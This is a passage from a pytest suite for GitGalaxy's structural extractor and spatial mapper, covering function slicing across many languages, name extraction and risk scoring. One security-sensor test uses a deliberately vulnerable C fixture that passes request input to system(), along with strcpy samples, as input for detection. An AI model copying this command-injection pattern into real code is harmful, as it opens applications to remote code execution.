    code = (
        "_complete_unalias() {\n"
        "    name=''\n"
        "    if test ${length $names} -ne 0 {\n"
        '        name="$names[-1]"\n'
        "    }\n"
        "    for $(alias | grep x) {\n"
        "        echo $it\n"
        "    }\n"
        "}\n"
        "\n"
        "_complete_kill() {\n"
        "    echo done\n"
        "}\n"
    )
    result = opt_detector.splice(code, "")
    names = [f["name"] for f in result["functions"]]

    assert "_complete_unalias" in names
    assert "_complete_kill" in names, f"function after a SerenityOS brace-block was swallowed: {names}"
    assert not any("Truncated" in n for n in names), f"scope desync not contained: {names}"


def test_detector_mode_d_blast_radius_containment():
    """
    #2405: when a Mode-D keyword desync leaves one scope open to EOF, the
    swallowed span is re-scanned for `func_start` matches instead of being
    emitted as a single file-spanning `_[Truncated]` satellite -- so a single
    desync costs one function, not every function after it.
    """
    opt_detector = StructuralExtractor("shell", MOCK_LANG_DEFS)
    code = (
        "desync_here() {\n"
        '    echo "note: use for-loops here"\n'  # bare `for` in an argument -> phantom +1, never closed
        "    :\n"
        "}\n"
        "\n"
        "still_found() {\n"
        "    echo ok\n"
        "}\n"
        "\n"
        "also_found() {\n"
        "    echo ok\n"
        "}\n"
    )
    result = opt_detector.splice(code, "")
    names = [f["name"] for f in result["functions"]]

    assert any("desync_here" in n for n in names)
    assert "still_found" in names, f"containment failed -- function lost to the desync: {names}"
    assert "also_found" in names, f"containment failed -- function lost to the desync: {names}"


def test_detector_mode_d_ruby_inline_modifier():
    """
    Proves the engine's Ruby inline modifier guard prevents trailing conditionals
    from artificially inflating the scope stack and swallowing the file.
    """
    opt_detector = StructuralExtractor("ruby", MOCK_LANG_DEFS)
    code = (
        "def calculate_risk()\n"
        "    risk_exposure = 100 if user.is_admin?\n"
        "    return risk_exposure unless risk_exposure > 50\n"
        "end\n"
        "\n"
        "def secondary_process()\n"
        "    puts 'Processing'\n"
        "end\n"
    )

    result = opt_detector.splice(code, "")

    assert len(result["functions"]) == 2, "Inline modifiers corrupted the stack depth and swallowed the file!"

    names = [f["name"] for f in result["functions"]]
    assert "calculate_risk" in names
    assert "secondary_process" in names


def test_detector_mode_d_ruby_nested_methods_inside_class():
    """
    #1262: Mode D's stack-depth counter used to only ever emit a satellite for
    the OUTERMOST open scope -- a `def` encountered while already inside a
    `class`/`module` body just adjusted the shared depth counter and got
    folded into the enclosing satellite's text instead of becoming its own
    FunctionNode. Since virtually every real Ruby method lives inside a
    class/module, this meant GitGalaxy detected 0/117 real methods in the
    language-crucible Ruby corpus. Proves nested `def`s (including a
    singleton `def self.foo`, correctly reporting the bare name) each get
    their own function satellite now, alongside the class itself.
    """
    opt_detector = StructuralExtractor("ruby", MOCK_LANG_DEFS)
    code = (
        "class Widget\n"
        "  def self.build\n"
        "    new\n"
        "  end\n"
        "\n"
        "  def initialize\n"
        "    @count = 0\n"
        "  end\n"
        "\n"
        "  def increment\n"
        "    @count += 1\n"
        "  end\n"
        "end\n"
    )

    result = opt_detector.splice(code, "")
    names = [f["name"] for f in result["functions"]]
    class_names = [c["name"] for c in result.get("classes", [])]

    assert "build" in names, "Singleton method nested in a class was swallowed!"
    assert "initialize" in names, "Nested method was swallowed into the enclosing class satellite!"
    assert "increment" in names, "Nested method was swallowed into the enclosing class satellite!"
    assert "Widget" in class_names, "The enclosing class's own satellite should still be reported."


def test_detector_mode_d_livecode_script_handlers():
    """
    #2410: LiveCode had no ScopeParsingRegistry entry, so it fell through to
    Mode B brace-slicing and produced exactly ONE FunctionNode for the entire
    98-file language-crucible corpus (781 correct raw func_start signals, 780
    dropped). Proves `on|command|function|getprop|setprop <name> ... end <name>`
    handlers each slice into their own block via keyword depth-tracking, that
    `end if`/`end repeat` don't leak or double-count, and that an
    `if COND then <statement>` one-liner (no `end if`) doesn't open a scope.
    """
    opt_detector = StructuralExtractor("livecode", MOCK_LANG_DEFS)
    code = (
        "on mouseUp\n"
        "   if the shiftKey is down then beep\n"  # one-liner, no `end if`
        "   if tCount > 0 then\n"
        "      repeat with i = 1 to tCount\n"
        "         put i after tResult\n"
        "      end repeat\n"
        "   end if\n"
        "end mouseUp\n"
        "\n"
        "private function computeTotal pRows\n"
        "   return the number of lines of pRows\n"
        "end computeTotal\n"
        "\n"
        "command logIt pMessage\n"
        '   write pMessage & return to file "log.txt"\n'
        "end logIt\n"
    )

    result = opt_detector.splice(code, "")
    names = [f["name"] for f in result["functions"]]

    assert names.count("mouseUp") == 1, f"handler mis-sliced (one-liner `if` leaked?): {names}"
    assert "computeTotal" in names
    assert "logIt" in names
    assert not any("Truncated" in n for n in names), f"a scope failed to close: {names}"

    mouse = next(f for f in result["functions"] if f["name"] == "mouseUp")
    assert mouse["coding_loc"] >= 6, "handler body line count collapsed"


def test_detector_mode_d_livecode_builder_handlers():
    """
    #2409/#2410: LiveCode Builder `.lcb` `handler <name>(...)` bodies slice the
    same keyword way, `foreign handler` FFI prototypes (no body) are ignored,
    and `handler type <Name>()` (a function-pointer typedef, not a callable)
    doesn't open a scope.
    """
    opt_detector = StructuralExtractor("livecode", MOCK_LANG_DEFS)
    code = (
        "module com.example.demo\n"
        "\n"
        'public foreign handler MCFooBuiltin(in x as Integer) returns nothing binds to "<builtin>"\n'
        "\n"
        "handler type CallbackThunk(in pValue as any) returns Boolean\n"
        "\n"
        "public handler DoWork(in pInput as String, out pResult as String)\n"
        "   if pInput is empty then\n"
        '      put "none" into pResult\n'
        "      return\n"
        "   end if\n"
        "   put pInput into pResult\n"
        "end handler\n"
        "\n"
        "private handler _helper()\n"
        "   return 42\n"
        "end handler\n"
        "\n"
        "end module\n"
    )

    result = opt_detector.splice(code, "")
    names = [f["name"] for f in result["functions"]]

    assert "DoWork" in names
    assert "_helper" in names
    assert "MCFooBuiltin" not in names, "foreign handler FFI prototype was counted as a function"
    assert "CallbackThunk" not in names and "type" not in names, "handler-type declaration was counted"
    assert not any("Truncated" in n for n in names), f"a scope failed to close: {names}"


def test_detector_mode_d_livecode_no_backslash_string_escape():
    """
    #2419: LiveCode has no `\\` string escapes. The Mode-D shield's escape-aware
    `"(?:\\\\.|[^"\\\\])*"` misread `"\\"` (a real one-char string) as an escaped
    quote, and a `/*` inside a later string literal then opened a bogus block
    comment that swallowed the enclosing handler(s) as one `_[Truncated]`
    satellite.
    """
    opt_detector = StructuralExtractor("livecode", MOCK_LANG_DEFS)
    code = (
        "on escapeLabel pLabel\n"
        '   replace quote with "\\" & quote in pLabel\n'
        "   return pLabel\n"
        "end escapeLabel\n"
        "\n"
        "on collectLibs\n"
        '   filter tItems with "Android/*"\n'
        "   repeat for each line tItem in tItems\n"
        "      put tItem & return after tResult\n"
        "   end repeat\n"
        "end collectLibs\n"
        "\n"
        "function tallyResult\n"
        "   return the number of lines of tResult\n"
        "end tallyResult\n"
    )
    result = opt_detector.splice(code, "")
    names = [f["name"] for f in result["functions"]]

    assert "escapeLabel" in names
    assert "collectLibs" in names
    assert "tallyResult" in names, f"handler after the `/*`-in-string was lost: {names}"
    assert not any("Truncated" in n for n in names), f"a scope failed to close: {names}"


# ==============================================================================
# TEST 6: MODE C (INDENTATION STRATIFICATION)
# ==============================================================================
def test_detector_mode_c_indentation():
    """
    Proves Mode C correctly tracks Python indentation to close scopes,
    preventing nested functions or trailing text from bleeding into the parent.
    """
    opt_detector = StructuralExtractor("python", MOCK_LANG_DEFS)
    code = (
        "def parent_process():\n"
        "    print('Starting')\n"
        "    if True:\n"
        "        assign_val = 1\n"
        "\n"  # Blank lines should not break the scope
        "def adjacent_process():\n"
        "    return False\n"
    )

    result = opt_detector.splice(code, "")

    assert len(result["functions"]) == 2, "Mode C failed to separate Python functions by indentation!"

    parent = result["functions"][0]
    assert parent["name"] == "parent_process"
    assert parent["loc"] == 4, "Mode C failed to accurately count lines inside the indentation block!"


def test_detector_yaml_block_scalar_does_not_swallow_following_steps():
    """#3277: a YAML `|`/`>` block scalar's embedded literal content (a shell or
    github-script JS body, complete with apostrophes/quotes) must not corrupt the
    indentation shield and blank out the real steps after it. Before the fix, the
    single-quote in `console.log('done')` paired with a later quote and erased the
    second step's `- name:`/`run:` keys, dropping it and letting the `script:` unit
    run to EOF."""
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    detector = StructuralExtractor("yaml", LANGUAGE_DEFINITIONS)
    code = (
        "jobs:\n"
        "  build:\n"
        "    steps:\n"
        "      - name: First step\n"
        "        uses: actions/github-script@v7\n"
        "        with:\n"
        "          script: |\n"
        "            const x = 'it\\'s here';\n"
        "            console.log('done');\n"
        "            if (x) { console.log('ok'); }\n"
        "      - name: Second step\n"
        "        run: |\n"
        "          echo 'second'\n"
    )
    result = detector.splice(code, "")
    names = {f["name"] for f in result["functions"]}
    assert "Second step" in names, f"block scalar swallowed the following step; got {names}"
    assert len(result["functions"]) == 2, f"expected 2 steps, got {len(result['functions'])}: {names}"


def test_detector_nested_function_is_counted_as_own_node_indentation():
    """
    Same #1041 regression as the brace-mode test above, for indentation-
    scoped languages (Python): a nested `def` must be extracted as its own
    FunctionNode with its own dedent-tracked scope, not silently merged into
    its enclosing function.
    """
    opt_detector = StructuralExtractor("python", MOCK_LANG_DEFS)
    code = "def outer():\n    def inner():\n        return 42\n    return inner()\n"

    result = opt_detector.splice(code, "")

    names = [f["name"] for f in result["functions"]]
    assert set(names) == {"outer", "inner"}, "Nested function was silently dropped from extraction!"

    by_name = {f["name"]: f for f in result["functions"]}
    assert (by_name["outer"]["start_line"], by_name["outer"]["end_line"]) == (1, 4)
    assert (by_name["inner"]["start_line"], by_name["inner"]["end_line"]) == (2, 3), (
        "Nested function's own scope wasn't independently dedent-bounded!"
    )


# ==============================================================================
# TEST 7: MODE A (GREEDY LABELS)
# ==============================================================================
def test_detector_mode_a_labels():
    """
    Proves Mode A correctly cleaves Assembly and COBOL blocks using greedy
    label matching until the next label or termination instruction.
    """
    opt_detector = StructuralExtractor("assembly", MOCK_LANG_DEFS)
    code = "INIT_SYSTEM:\n    MOV EAX, 1\n    PUSH EAX\n    CALL SETUP\nERROR_HANDLER:\n    POP EAX\n    RET\n"

    result = opt_detector.splice(code, "")

    assert len(result["functions"]) >= 2, "Mode A failed to slice Assembly labels!"

    func_names = [f["name"] for f in result["functions"]]
    assert "INIT_SYSTEM" in func_names
    assert "ERROR_HANDLER" in func_names


# ==============================================================================
# TEST 8: LEVEL 3 WIRING & FUNCTION CLASSIFICATION
# ==============================================================================
def test_detector_classification_and_wiring():
    """
    Proves the engine extracts outbound function calls (calls_out_to) for Level 3
    topology wiring and accurately classifies function types based on naming heuristics.
    """
    opt_detector = StructuralExtractor("python", MOCK_LANG_DEFS)
    code = "def save_user_data(user_id):\n    validate_id(user_id)\n    db_insert(user_id)\n    return True\n"

    result = opt_detector.splice(code, "")
    func = result["functions"][0]

    assert "validate_id" in func["calls_out_to"], "Failed to extract Level 3 outbound calls!"
    assert "db_insert" in func["calls_out_to"], "Failed to extract Level 3 outbound calls!"
    assert func["type_id"] == "mutation", "Failed to classify 'save_user_data' as a mutation!"


def test_detector_calls_out_language_ignore_union():
    """
    Proves the per-language `_calls_out_ignore` rule (Epic #3264 Phase 3) is
    unioned with the global ignore set. A language declared
    `identifier_case: insensitive` compares it casefolded (lowercase words filter
    in any spelling); #3359: every other language compares it exactly, so a
    keyword never swallows a capitalised callee. The global set keeps filtering
    its keywords (`sizeof`); #3361: a built-in like `print` is a call.
    """

    def defs(identifier_case):
        definition = {
            "lexical_family": "single_line_only",
            "rules": {
                "func_start": re.compile(r"^[ \t]*def\s+([a-zA-Z_][a-zA-Z0-9_]*)\s*\(", re.M),
                "calls_out": re.compile(r"\b([a-zA-Z_][a-zA-Z0-9_]*)\s*\("),
                "_calls_out_ignore": frozenset({"open"}),
            },
        }
        if identifier_case:
            definition["identifier_case"] = identifier_case
        return {"fortranish": definition}

    code = (
        "def dispatch(unit):\n    OPEN(unit)\n    Open(unit)\n    open(unit)\n"
        "    sizeof(unit)\n    print(unit)\n    db_insert(unit)\n"
    )

    folded = StructuralExtractor("fortranish", defs("insensitive")).splice(code, "")["functions"][0]
    assert folded["calls_out_to"] == ["print", "db_insert"], (
        "_calls_out_ignore must filter casefolded (OPEN/Open/open) in a case-insensitive language "
        f"and the global set must keep filtering keywords (sizeof); got {folded['calls_out_to']}"
    )

    exact = StructuralExtractor("fortranish", defs(None)).splice(code, "")["functions"][0]
    assert exact["calls_out_to"] == ["OPEN", "Open", "print", "db_insert"], (
        f"a case-sensitive language filters only the exact spelling; got {exact['calls_out_to']}"
    )


# ==============================================================================
# TEST 9: GHOST TETHER & METADATA EXTRACTION
# ==============================================================================
def test_detector_ghost_tether_and_metadata():
    """
    Proves the engine correctly parses the decoupled comment stream to extract
    ownership/purpose, and successfully maps docstrings back to their physical functions.
    """
    opt_detector = StructuralExtractor("python", MOCK_LANG_DEFS)
    code = (
        "def compute_hash():\n"
        "    '''\n"
        "    This is the internal docstring tethered to compute_hash.\n"
        "    '''\n"
        "    return True\n"
    )

    comment_stream = "# Architect: Ada Lovelace\n# Purpose: Handles core cryptographic operations.\n"

    # We must pass raw_content to allow the Ghost Tether to search coordinates
    result = opt_detector.splice(code, comment_stream, raw_content=code)

    # Check File Metadata
    assert result["metadata"]["ownership"] == "Ada Lovelace", "Failed to decode ownership from comment stream!"
    assert "cryptographic operations" in result["metadata"]["purpose"], "Failed to decode purpose from comment stream!"

    # Check Ghost Tether (Function-level docstring)
    func = result["functions"][0]
    assert "internal docstring tethered" in func["docstring"], (
        "Failed to tether the docstring to the physical function bounds!"
    )
    # Regression guard for #246
    assert "return True" not in func["docstring"], (
        "Docstring extraction ran past the closing delimiter and swallowed code!"
    )


def test_extract_name_keeps_national_and_unicode_letters():
    """#3520: the final token charset was ASCII-only, so navikt/DSF's PL/I
    `OVERFØR_TIL_MAP: PROC;` was stored as `R_TIL_MAP` and no CALL could link to it.
    The func_start regex already captured the whole name; the normalizer cut it."""
    pli = StructuralExtractor("pli", MOCK_LANG_DEFS)
    assert pli._extract_name("OVERFØR_TIL_MAP") == "OVERFØR_TIL_MAP"
    assert pli._extract_name("ÅPNE_DATABASE") == "ÅPNE_DATABASE"
    assert pli._extract_name("SCAN@#$") == "SCAN@#$"  # national characters in a name

    java = StructuralExtractor("java", MOCK_LANG_DEFS)
    assert java._extract_name("prüfeEingabe(") == "prüfeEingabe"
    # `@` stays a separator outside the mainframe languages (annotations, decorators).
    assert java._extract_name("@Override run") == "run"


# ==============================================================================
# TEST 10: OOP & MACRO NAME EXTRACTOR SHIELDS
# ==============================================================================
def test_detector_cpp_objc_name_extraction():
    """
    Proves the _extract_name logic safely isolates overloaded C++ operators,
    C++ testing macros, and Objective-C method signatures without destroying them.
    """
    opt_detector = StructuralExtractor("cpp", MOCK_LANG_DEFS)

    # Objective-C
    assert opt_detector._extract_name("- (void)initWithObjects:(NSArray *)objects {") == "initWithObjects"
    assert opt_detector._extract_name("+ (instancetype)sharedInstance;") == "sharedInstance"

    # C++ Operators
    # #1263: an out-of-line qualified operator overload must keep its class
    # qualifier (`MyClass::operator<<`), not just the bare `operator<<` --
    # func_start's own regex has captured the qualified form since #813/#821,
    # and dropping it here collided every same-symbol operator overload
    # across every class in a file into one function_data row.
    assert opt_detector._extract_name("MyClass::operator<<(std::ostream& os)") == "MyClass::operator<<"
    assert opt_detector._extract_name("operator bool() const") == "operator bool"
    assert opt_detector._extract_name("operator()()") == "operator()"

    # C++ Destructors
    # #1263: `~` must survive the final token-cleanup charset -- otherwise a
    # qualified destructor collides with its own class's constructor
    # (`MyClass::~MyClass` collapsing to plain `MyClass`).
    assert opt_detector._extract_name("MyClass::~MyClass()") == "MyClass::~MyClass"
    assert opt_detector._extract_name("Outer::Inner::~Inner()") == "Outer::Inner::~Inner"

    # C++ Macros
    assert opt_detector._extract_name("BOOST_AUTO_TEST_CASE(MyTestName)") == "MyTestName"
    assert opt_detector._extract_name("TEST_F(MySuite, MyGTestName)") == "MySuite"

    # #1565: Haskell's idiomatic trailing-apostrophe ("prime") naming
    # convention must survive this final token-cleanup charset intact --
    # otherwise a primed sibling like `convertWithOpts'` collapses onto its
    # unprimed counterpart `convertWithOpts`, the same collision shape #1263
    # fixed for C++ destructors/operators above.
    # func_start's own regex captures just the bare identifier for haskell
    # (the group `_slice_by_indentation` passes to `_extract_name` is
    # already isolated to the name), so that's the realistic input here.
    hs_detector = StructuralExtractor("haskell", MOCK_LANG_DEFS)
    assert hs_detector._extract_name("convertWithOpts'") == "convertWithOpts'"
    assert hs_detector._extract_name("  isWarning") == "isWarning"

    # BUG FIX (2026-08-21, tri-comparison-ledger-sweep follow-up): a Cython Tempita
    # codegen placeholder in a cdef return type (`cdef {{memviewslice_name}}
    # *get_slice_from_memview(...)`, cython/MemoryView.pyx) isn't a real body-opening
    # brace, but the split("{") truncation this function uses couldn't tell the
    # difference -- it cut the match down to just "cdef ", recording the bogus
    # function name "cdef" instead of the real "get_slice_from_memview".
    py_detector = StructuralExtractor("python", MOCK_LANG_DEFS)
    assert py_detector._extract_name("cdef {{memviewslice_name}} *get_slice_from_memview(") == "get_slice_from_memview"
    assert py_detector._extract_name("cdef {{el_type}} TargetFunc(") == "TargetFunc"


# ==============================================================================
# TEST 11: ADVANCED APPSEC SENSORS (PHASE 4)
# ==============================================================================
def test_detector_advanced_appsec_sensors():
    """
    Proves the Phase 4 spatial correlation matrix correctly calculates metrics
    for unmitigated Memory Leaks and Race Conditions.
    """
    opt_detector = StructuralExtractor("c", MOCK_LANG_DEFS)
    code = (
        "void vulnerable_rce() { system(request_get()); }\n"
        "void race_condition() { std::thread t(worker); shared_state = 1; }\n"
        "void memory_leak() { malloc(100); }\n"
    )

    result = opt_detector.splice(code, "")
    eqs = result["equations"]
    mits = result["mitigation_telemetry"]

    # Since #2813 the recorded counts are raw; the corroborations and amplifiers
    # are tallies applied in the weighted view.

    # 2. Race Conditions: concurrency overlapping with unlocked flux (+5 per pairing)
    assert eqs.get("concurrency", 0) == 1, "Recorded concurrency must be the raw hit count (#2813)"
    assert mits.get("amplified_race_conditions", 0) >= 1, "Failed to log the Race Condition telemetry!"
    assert weighted_count(eqs, mits, "concurrency") >= 6, "Failed to amplify the Race Condition penalty!"

    # 3. Memory Leaks: unmitigated alloc
    assert eqs.get("memory_alloc", 0) >= 1, "Failed to flag the unmitigated Memory Leak!"
    assert mits.get("mitigated_memory_allocs", 0) == 0


# ==============================================================================
# TEST 47: SATELLITE-SCOPED DAMPENER CORRELATION (#346 phase 1)
# ==============================================================================
def test_detector_dampeners_do_not_cross_function_boundaries():
    """
    Regression test for #346 phase 1: a safety/cleanup call in one function
    must not silently cancel a danger/leak signal in a DIFFERENT function,
    even though both are well within the old flat 500-char correlation
    radius. Before this fix, the two functions below (under 150 total
    characters apart) would have had their risk fully cancelled out.
    """
    opt_detector = StructuralExtractor("c", MOCK_LANG_DEFS)
    code = (
        "void dangerous_one() {\n    strcpy(buf, input);\n}\n\nvoid safe_two() {\n    strncpy(buf2, input2, 10);\n}\n"
    )

    result = opt_detector.splice(code, "")
    eqs = result["equations"]
    mits = result["mitigation_telemetry"]

    assert weighted_count(eqs, mits, "high_risk_execution") == 1, (
        "A safety call in a DIFFERENT function must not mitigate this danger signal -- "
        "cross-function dampening regressed!"
    )
    assert mits.get("mitigated_danger", 0) == 0, (
        "mitigated_danger should be 0: the only safety call is in an unrelated function"
    )


def test_detector_dampeners_still_apply_within_same_function():
    """The same safety/cleanup call, when it's genuinely inside the SAME function, still mitigates."""
    opt_detector = StructuralExtractor("c", MOCK_LANG_DEFS)
    code = "void guarded() {\n    strcpy(buf, input);\n    strncpy(buf2, input2, 10);\n}\n"

    result = opt_detector.splice(code, "")
    eqs = result["equations"]
    mits = result["mitigation_telemetry"]

    assert eqs.get("high_risk_execution", 0) == 1, "Recorded count stays the raw hit (#2813)"
    assert mits.get("mitigated_danger", 0) == 1
    assert weighted_count(eqs, mits, "high_risk_execution") == 0, (
        "Same-function safety call should still mitigate this danger signal in the weighted view"
    )


# ==============================================================================
# TEST 12: CATASTROPHIC FALLBACKS (HARDWARE GUILLOTINES)
# ==============================================================================
def test_detector_catastrophic_fallbacks():
    """
    Proves the engine gracefully zeroes out payloads on standard exceptions to prevent
    pool crashes, but explicitly raises TimeoutError to allow the Worker to kill the thread.
    """
    import pytest

    opt_detector = StructuralExtractor("python", MOCK_LANG_DEFS)

    # 1. Standard Exception -> Returns zeroed Ghost Mass payload
    with patch.object(
        opt_detector,
        "_partition_segments",
        side_effect=ValueError("Catastrophic parsing failure"),
    ):
        result = opt_detector.splice("def foo(): pass", "# Architect: Joe")
        assert result["equations"] == {}, "Fallback did not return an empty equations dict!"
        assert result["logic_density"] == 0.0, "Fallback did not zero out logic density!"
        assert result["metadata"]["ownership"] == "Joe", "Fallback destroyed the Ghost Mass metadata!"

    # 2. TimeoutError -> Hardware Guillotine drops cleanly
    with (
        patch.object(
            opt_detector,
            "_partition_segments",
            side_effect=TimeoutError("Hardware thread timeout exceeded"),
        ),
        pytest.raises(TimeoutError),
    ):
        opt_detector.splice("def foo(): pass", "")


# ==============================================================================
# SPATIAL MAPPER: 3D SPATIAL GEOMETRY & MAPPING
# ==============================================================================


@pytest.fixture
def spatial_mapper():
    """Initializes the 3D mapping engine."""
    return SpatialMapper()


def test_spatial_mapper_magnitude_extraction(spatial_mapper):
    """Proves the engine extracts structural magnitude natively or via fallback telemetry."""
    # 1. Primary: Forensics Dictionary
    assert spatial_mapper._get_magnitude({"forensics": {"structural_mass": 42.0}}) == 42.0

    # 2. Secondary: Processed File Impact
    assert spatial_mapper._get_magnitude({"file_impact": 15.5}) == 15.5

    # 3. Fallback: Raw Function Impact
    assert spatial_mapper._get_magnitude({"sum_fxn_impact": 7.0}) == 7.0


def test_spatial_mapper_deterministic_jitter(spatial_mapper):
    """
    Proves the pseudo-random jitter is perfectly deterministic based on the MD5 hash
    of the filename. This ensures the WebGPU map doesn't mutate on refresh.
    """
    val1 = spatial_mapper._hash_jitter("auth_service", 100.0)
    val2 = spatial_mapper._hash_jitter("auth_service", 100.0)
    val3 = spatial_mapper._hash_jitter("database_service", 100.0)

    assert val1 == val2, "Jitter is not deterministic! The map will warp on reload."
    assert val1 != val3, "Jitter failed to differentiate distinct files!"
    assert -100.0 <= val1 <= 100.0, "Jitter violated its amplitude constraints!"


def test_spatial_mapper_sectorization_and_monolith(spatial_mapper):
    """
    Proves the engine correctly groups files into sector constellations by their
    parent directories, and traps root files in the __monolith__.
    """
    files = [
        {"path": "main.py", "file_impact": 10.0},
        {"path": "src/api.py", "file_impact": 20.0},
        {"path": "src/db.py", "file_impact": 30.0},
        {"path": "tests/e2e/test_auth.py", "file_impact": 5.0},
    ]

    mapped = spatial_mapper.map_repository(files)

    # 1. Verify 3D coordinates were injected into every file
    assert all("pos_x" in f for f in mapped), "Missing X coordinates!"
    assert all("pos_y" in f for f in mapped), "Missing Y coordinates!"
    assert all("pos_z" in f for f in mapped), "Missing Z coordinates!"

    # 2. Verify Sector Assignments
    monolith = [f for f in mapped if f.get("directory_group") == "__monolith__"]
    src_group = [f for f in mapped if f.get("directory_group") == "src"]
    test_group = [f for f in mapped if f.get("directory_group") == "tests/e2e"]

    assert len(monolith) == 1, "Root file evaded the monolith!"
    assert len(src_group) == 2, "Failed to group sibling files into the same sector!"
    assert len(test_group) == 1, "Failed to handle nested directory sectors!"


def test_spatial_mapper_ray_casting_collision_avoidance(spatial_mapper):
    """
    Proves the angular spatial hashing engine prevents massive constellations
    from spawning inside each other (overlapping geometry).
    """
    # Create two astronomically massive stars in different sectors
    files = [
        {"path": "alpha_quadrant/core.py", "file_impact": 10000.0},
        {"path": "beta_quadrant/core.py", "file_impact": 10000.0},
    ]

    mapped = spatial_mapper.map_repository(files)
    f1, f2 = mapped[0], mapped[1]

    # Calculate Euclidean distance between the two supermassive stars (X and Z plane)
    distance = math.hypot(f1["pos_x"] - f2["pos_x"], f1["pos_z"] - f2["pos_z"])

    # Calculate their physical radius footprints
    footprint = spatial_mapper._calculate_spatial_clearance(10000.0)

    # Because of the step_factor (1.5x) in the math engine, the distance between them
    # MUST be significantly larger than a single footprint to prevent a visual crash.
    assert distance > footprint * 1.5, "Ray-Caster failed! Massive constellations are overlapping in 3D space."


def test_spatial_mapper_uses_parent_logger_when_provided():
    """Proves the mapper attaches as a child of a supplied parent logger instead of
    creating its own root-level logger."""
    parent = logging.getLogger("gitgalaxy_parent_test")
    parent.setLevel(logging.DEBUG)

    mapper = SpatialMapper(parent_logger=parent)

    assert mapper.logger.name == "gitgalaxy_parent_test.spatial_mapper"
    assert mapper.logger.level == logging.DEBUG


def test_spatial_mapper_supermassive_sector_registers_in_all_bins(spatial_mapper):
    """
    Proves the spatial-hash registration handles a sector so massive that its
    effective placement radius (post MACRO_STEP_FACTOR) envelops the origin --
    i.e. eff_pr >= dist_to_center for the very first sector placed. This forces
    the "register in every angular bin" branch (as opposed to the normal
    angular-arc calculation), which no other test exercises: every other fixture
    uses a handful of files, never enough for one sector's hull_radius to blow
    past its own distance-to-center.
    """
    # A single sector with enough sibling files that its hull radius
    # (footprint + sqrt(n) * MICRO_SPACING) overtakes CORE_EXCLUSION_RADIUS by
    # more than the MACRO_STEP_FACTOR margin requires.
    files = [{"path": f"monolith/file_{i}.py", "file_impact": 10.0} for i in range(700)]

    mapped = spatial_mapper.map_repository(files)

    # No crash, and every node still got real coordinates -- the actual
    # behavior under test is line coverage of the all-bins registration branch,
    # which has no externally observable side effect beyond "didn't crash and
    # kept placing nodes correctly."
    assert len(mapped) == 700
    assert all("pos_x" in f and "pos_z" in f for f in mapped)


# ==============================================================================
# TEST 13: THE PROSE & SINGULARITY BYPASS
# ==============================================================================
@pytest.mark.smoke
def test_detector_prose_and_empty_bypass():
    """Proves the engine gracefully aborts on Markdown, low confidence, or empty streams."""
    opt_detector = StructuralExtractor("markdown", MOCK_LANG_DEFS)

    # 1. Prose/Confidence Bypass
    res_prose = opt_detector.splice("## Header", "comment", confidence=0.40)
    assert res_prose["logic_density"] == 0.0, "Prose bypass failed to abort on low confidence!"

    # 2. Empty Code Stream Bypass
    splicer_py = StructuralExtractor("python", MOCK_LANG_DEFS)
    res_empty = splicer_py.splice("", "comment")
    assert res_empty["logic_density"] == 0.0, "Empty stream bypass failed to abort!"


# ==============================================================================
# TEST 14: FUNCTION TAXONOMY CLASSIFICATION
# ==============================================================================
def test_detector_function_classification():
    """Proves the engine accurately classifies function textures based on naming heuristics."""
    opt_detector = StructuralExtractor("python", MOCK_LANG_DEFS)
    code = (
        "def handle_click_event():\n    pass\n"
        "def parse_raw_text():\n    pass\n"
        "def is_valid_user():\n    pass\n"
        "def test_identity():\n    pass\n"
        "def generate_uuid():\n    pass\n"
    )
    res = opt_detector.splice(code, "")

    types = {f["name"]: f["type_id"] for f in res["functions"]}
    assert types.get("handle_click_event") == "event", "Failed to classify 'handle' as event!"
    assert types.get("parse_raw_text") == "logic", "Failed to classify 'parse' as logic!"
    assert types.get("is_valid_user") == "check", "Failed to classify 'is_' as check!"
    assert types.get("test_identity") == "verification", "Failed to classify 'test' as verification!"
    assert types.get("generate_uuid") == "standard", "Failed to fallback to standard taxonomy!"


# ==============================================================================
# TEST 15: RUBY SHIELDS & MAKEFILE NAME EXTRACTION
# ==============================================================================
def test_detector_ruby_literals_and_makefile_extraction():
    """Proves Ruby % literals are shielded and Makefile variables are extracted correctly."""
    # 1. Ruby % literals
    splicer_rb = StructuralExtractor("ruby", MOCK_LANG_DEFS)
    ruby_code = "def foo\n  x = %q{this is a string}\n  y = %W[a b c]\nend"
    safe_ruby = splicer_rb._apply_literal_shield(ruby_code, "ruby")
    assert "%q{" not in safe_ruby, "Failed to shield Ruby %q literal!"

    # 2. Makefile Name Extraction
    splicer_make = StructuralExtractor("makefile", MOCK_LANG_DEFS)
    name = splicer_make._extract_name("$(TARGET):")
    assert name == "$(TARGET)", "Makefile shield failed to preserve $(...) syntax!"

    # 3. C-Style ARGS Shield
    splicer_c = StructuralExtractor("c", MOCK_LANG_DEFS)
    c_name = splicer_c._extract_name("void my_func ARGS1(int x) {")
    assert c_name == "my_func", "C-Style ARGS macro shield failed!"


# ==============================================================================
# TEST 16: MISSING DEPENDENCY FALLBACKS
# ==============================================================================
@patch("gitgalaxy.core.detector.HAS_TIKTOKEN", False)
def test_detector_missing_tiktoken_fallback():
    """Proves the engine won't crash or poison datasets if tiktoken is missing."""
    opt_detector = StructuralExtractor("python", MOCK_LANG_DEFS)
    res = opt_detector.splice("def foo(): pass", "")

    assert res["token_mass"] is None, "Fallback failed to return None for token mass!"
    assert res["financial_read_cost"] is None, "Fallback failed to neutralize financial cost!"


# ==============================================================================
# TEST 17: MODE E (EXOTIC TERMINATOR CLEAVING)
# ==============================================================================
def test_detector_mode_e_erlang_cleaving():
    """Proves Mode E correctly chops Erlang/Prolog using terminators (.) instead of braces."""
    # Inject temporary Erlang config into the mock
    MOCK_LANG_DEFS["erlang"] = {
        "lexical_family": "c_style_comment",
        "rules": {"func_start": re.compile(r"^[a-z_][a-zA-Z0-9_]*\s*(?:\(|->)", re.M)},
    }
    opt_detector = StructuralExtractor("erlang", MOCK_LANG_DEFS)
    code = "server_loop() ->\n    receive\n        msg -> ok\n    end.\n\nshutdown() ->\n    halt.\n"

    with patch("gitgalaxy.core.detector.ScopeParsingRegistry.get_mode", return_value="mode_e"):
        result = opt_detector.splice(code, "")

    assert len(result["functions"]) == 2, "Mode E failed to cleave Erlang blocks!"
    names = [f["name"] for f in result["functions"]]
    assert "server_loop" in names
    assert "shutdown" in names


# ==============================================================================
# TEST 18: APPSEC RCE FUNNEL AMPLIFICATION
# ==============================================================================
def test_detector_appsec_rce_funnel_amplification():
